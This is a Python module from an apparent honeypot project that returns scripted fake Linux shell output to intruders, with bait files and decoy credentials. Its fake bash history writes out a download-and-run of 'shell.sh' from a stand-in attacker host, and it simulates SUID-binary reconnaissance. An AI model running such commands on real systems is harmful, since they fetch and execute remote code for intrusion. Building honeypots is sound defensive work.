# ============================================================
#  listener/fake_os.py  —  Simulated OS Responses
#  Adaptive Generative AI Honeypot  |  Module 1
#
#  NOTE: In Module 2 this entire file is REPLACED by the
#  LLM Persona Engine. For now it returns static replies so
#  you can test the full listener pipeline end-to-end.
# ============================================================

import os
import random

# ── Fake filesystem ─────────────────────────────────────────
FAKE_FS = {
    "/home/user": ["Desktop", "Documents", "Downloads", ".bash_history", ".ssh"],
    "/home/user/Documents": ["report.pdf", "notes.txt", "credentials_backup.txt"],
    "/home/user/.ssh": ["authorized_keys", "known_hosts"],
    "/etc": ["passwd", "shadow", "hostname", "hosts", "crontab", "ssh", "nginx"],
    "/var/www/html": ["index.html", "wp-config.php", "README.md"],
    "/tmp": ["sess_a3f2", "upload.sh", ".nfs00001"],
    "/root": ["Permission denied"],
}

FAKE_PASSWD = """root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
user:x:1000:1000:Ubuntu User,,,:/home/user:/bin/bash
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
mysql:x:112:117:MySQL Server,,,:/nonexistent:/bin/false"""

FAKE_SHADOW = """root:$6$xyz$hashedpassword123:18900:0:99999:7:::
user:$6$abc$anotherhash456:19200:0:99999:7:::"""

FAKE_HISTORY = """ls -la
cat /etc/passwd
wget http://evil.example.com/shell.sh
chmod +x shell.sh
./shell.sh
ssh root@192.168.1.1
find / -perm -4000 2>/dev/null
uname -a"""

NETWORK_INTERFACES = """eth0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>  mtu 1500
        inet 10.0.2.15  netmask 255.255.255.0  broadcast 10.0.2.255
        ether 08:00:27:3a:b1:c2  txqueuelen 1000  (Ethernet)
lo: flags=73<UP,LOOPBACK,RUNNING>  mtu 65536
        inet 127.0.0.1  netmask 255.0.0.0"""

# ── Response logic ──────────────────────────────────────────

def get_response(command: str, session) -> str:
    """
    Return a realistic fake OS response for the given command.
    session is a Session object so we can track current_dir etc.
    """
    cmd = command.strip()
    if not cmd:
        return ""

    parts   = cmd.split()
    base    = parts[0].lower() if parts else ""
    args    = parts[1:] if len(parts) > 1 else []
    arg_str = " ".join(args)

    # ── Navigation ──────────────────────────────────────────
    if base == "whoami":
        return "user"

    if base == "id":
        return "uid=1000(user) gid=1000(user) groups=1000(user),4(adm),24(cdrom),27(sudo)"

    if base == "pwd":
        return session.current_dir

    if base == "cd":
        target = arg_str or "/home/user"
        if target == "..":
            session.current_dir = os.path.dirname(session.current_dir) or "/"
        elif target.startswith("/"):
            session.current_dir = target
        else:
            session.current_dir = os.path.join(session.current_dir, target)
        return ""

    if base == "ls":
        path = arg_str.replace("-la", "").replace("-l", "").replace("-a", "").strip()
        path = path or session.current_dir
        files = FAKE_FS.get(path, FAKE_FS.get(session.current_dir, ["(empty)"]))
        if "-l" in cmd or "-la" in cmd:
            lines = [f"total {random.randint(20,80)}"]
            for f in files:
                size = random.randint(100, 99999)
                lines.append(f"-rw-r--r-- 1 user user {size:>6}  Apr 10 14:22  {f}")
            return "\n".join(lines)
        return "  ".join(files)

    # ── System info ─────────────────────────────────────────
    if base == "uname":
        return "Linux ubuntu-server 5.4.0-182-generic #202-Ubuntu SMP Fri Apr 26 12:29:36 UTC 2024 x86_64 x86_64 x86_64 GNU/Linux"

    if base in ("hostname", "cat") and "/etc/hostname" in cmd:
        return "ubuntu-server"

    if base == "uptime":
        return " 14:22:01 up 42 days,  3:11,  1 user,  load average: 0.08, 0.12, 0.09"

    if base == "date":
        return "Mon Apr 13 14:22:01 UTC 2026"

    if base in ("ps", "ps aux"):
        return (
            "USER       PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND\n"
            "root         1  0.0  0.1 169024 13052 ?        Ss   Apr10   0:04 /sbin/init\n"
            "root       456  0.0  0.0  72300  5400 ?        Ss   Apr10   0:00 /usr/sbin/sshd\n"
            "www-data   812  0.0  0.2 421244 22140 ?        S    Apr10   0:15 /usr/sbin/apache2\n"
            "mysql      899  0.1  1.4 1832040 119288 ?      Sl   Apr10   5:32 /usr/sbin/mysqld\n"
            f"user      {random.randint(1000,9999)}  0.0  0.0  20248  3012 pts/0    Ss   14:21   0:00 -bash\n"
        )

    if base == "ifconfig" or cmd == "ip a":
        return NETWORK_INTERFACES

    if base == "env":
        return (
            "SHELL=/bin/bash\nPWD=/home/user\nHOME=/home/user\n"
            "USER=user\nPATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin\n"
            "LANG=en_US.UTF-8\nTERM=xterm-256color"
        )

    # ── File reading ─────────────────────────────────────────
    if base == "cat":
        if "/etc/passwd" in cmd:       return FAKE_PASSWD
        if "/etc/shadow" in cmd:       return "cat: /etc/shadow: Permission denied"
        if ".bash_history" in cmd:     return FAKE_HISTORY
        if "wp-config.php" in cmd:
            return ("<?php\ndefine('DB_NAME', 'wordpress_db');\n"
                    "define('DB_USER', 'wp_user');\n"
                    "define('DB_PASSWORD', 'P@ssw0rd_2024!');\n"
                    "define('DB_HOST', 'localhost');\n?>")
        if "credentials" in cmd:
            return "admin:SuperSecretPass123\nbackup_user:backup2024!"
        return f"cat: {arg_str}: No such file or directory"

    # ── Network tools (common attacker recon) ────────────────
    if base in ("wget", "curl"):
        return f"--2026-04-13 14:22:05--  {arg_str}\nResolving {arg_str.split('/')[2] if '/' in arg_str else arg_str}... failed: Name or service not known."

    if base == "netstat" or cmd == "ss -tulnp":
        return (
            "Active Internet connections (only servers)\n"
            "Proto Recv-Q Send-Q Local Address    Foreign Address  State\n"
            "tcp        0      0 0.0.0.0:22       0.0.0.0:*        LISTEN\n"
            "tcp        0      0 0.0.0.0:80       0.0.0.0:*        LISTEN\n"
            "tcp        0      0 127.0.0.1:3306   0.0.0.0:*        LISTEN\n"
            "tcp        0      0 0.0.0.0:443      0.0.0.0:*        LISTEN"
        )

    # ── Privilege escalation attempts ────────────────────────
    if base == "sudo":
        return "[sudo] password for user: \nSorry, try again.\n[sudo] password for user: \nSorry, try again.\nsudo: 3 incorrect password attempts"

    if base == "su":
        return "Password: \nsu: Authentication failure"

    # ── Package / system commands ────────────────────────────
    if base in ("apt", "apt-get"):
        if "install" in cmd:
            pkg = args[-1] if args else "package"
            return (f"Reading package lists... Done\nBuilding dependency tree\n"
                    f"E: Unable to fetch package {pkg}: Network unreachable")
        return "apt 2.0.10 (amd64)"

    if base == "python3" or base == "python":
        return "Python 3.8.10 (default, Nov 14 2022, 12:59:47)\n[GCC 9.4.0] on linux"

    if base == "find":
        if "suid" in cmd or "perm -4000" in cmd:
            return ("/usr/bin/newgrp\n/usr/bin/passwd\n/usr/bin/chfn\n"
                    "/usr/bin/sudo\n/usr/bin/pkexec\n/bin/mount\n/bin/su")
        return ""

    if base == "history":
        return FAKE_HISTORY

    if base in ("exit", "logout", "quit"):
        return "__EXIT__"   # signal to close session

    if base == "clear":
        return "\033[2J\033[H"  # ANSI clear screen

    if base == "help":
        return ("GNU bash, version 5.0.17(1)-release\n"
                "Type 'man' for help on a command.\n"
                "Common commands: ls, cd, cat, grep, find, ps, netstat, uname, whoami")

    # ── Default: unknown command ─────────────────────────────
    return f"bash: {parts[0]}: command not found"
